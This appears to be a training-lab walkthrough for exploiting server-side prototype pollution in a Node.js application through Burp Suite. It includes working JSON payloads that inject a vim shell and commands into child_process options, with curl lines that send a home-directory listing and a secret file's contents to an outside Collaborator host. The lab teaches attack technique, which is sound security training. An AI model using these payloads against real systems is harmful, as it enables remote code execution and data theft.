##### Study the address change feature

1. Log in and visit your account page. Submit the form for updating your billing and delivery address.
    
2. In Burp, go to the **Proxy > HTTP history** tab and find the `POST /my-account/change-address` request.
    
3. Observe that when you submit the form, the data from the fields is sent to the server as JSON. Notice that the server responds with a JSON object that appears to represent your user. This has been updated to reflect your new address information.
    
4. Send the request to Burp Repeater.
    

##### Identify a prototype pollution source

1. In Repeater, add a new property to the JSON with the name `__proto__`, containing an object with a `json spaces` property.

```
"__proto__": {
    "json spaces":10
}
```

2. Send the request.
    
3. In the **Response** panel, switch to the **Raw** tab. Notice that the JSON indentation has increased based on the value of your injected property. This strongly suggests that you have successfully polluted the prototype.
##### Probe for remote code execution

1. Go to the admin panel and observe that there's a button for running maintenance jobs.
    
2. Click the button and observe that this triggers background tasks that cleanup the database and filesystem. This is a classic example of the kind of functionality that may spawn node child processes.
    
3. Try polluting the prototype with a set of malicious properties that control the options passed to the `child_process.execSync()` method. The injected command should trigger an interaction with the public Burp Collaborator server:

```
"__proto__": {
    "shell":"vim",
    "input":":! curl https://YOUR-COLLABORATOR-ID.oastify.com\n"
}
```

4. Send the request.
    
5. In the browser, go to the admin panel and trigger the maintenance jobs. Observe that, after a short delay, these fail to run.
    
6. In Burp, go to the **Collaborator** tab and poll for interactions. Observe that you have received several interactions. This confirms the remote code execution.
    

##### Leak the hidden file name

1. In Burp Repeater, modify the payload in your malicious `input` parameter to a command that leaks the contents of Carlos's home directory to the public Burp Collaborator server. The following is one approach for doing this:
    
    `"input":":! ls /home/carlos | base64 | curl -d @- https://YOUR-COLLABORATOR-ID.oastify.com\n"`
2. Send the request.
    
3. In the browser, go to the admin panel and trigger the maintenance jobs again.
    
4. Go to the **Collaborator** tab and poll for interactions.
    
5. Notice that you have received a new HTTP `POST` request with a Base64-encoded body.
    
6. Decode the contents of the body to reveal the names of two entries: `node_apps` and `secret`.
    

##### Exfiltrate the contents of the secret file

1. In Burp Repeater, modify the payload in your malicious input parameter to a command that exfiltrates the contents of the file `/home/carlos/secret` to the public Burp Collaborator server. The following is one approach for doing this:
    
    `"input":":! cat /home/carlos/secret | base64 | curl -d @- https://YOUR-COLLABORATOR-ID.oastify.com\n"`
2. Send the request.
    
3. In the browser, go to the admin panel and trigger the maintenance jobs again.
    
4. Go to the **Collaborator** tab and poll for interactions.
    
5. Notice that you have received a new HTTP `POST` request with a Base64-encoded body.
    
6. Decode the contents of the body to reveal the secret.
    
7. In your browser, go to the lab banner and click **Submit solution**. Submit the decoded secret to solve the lab.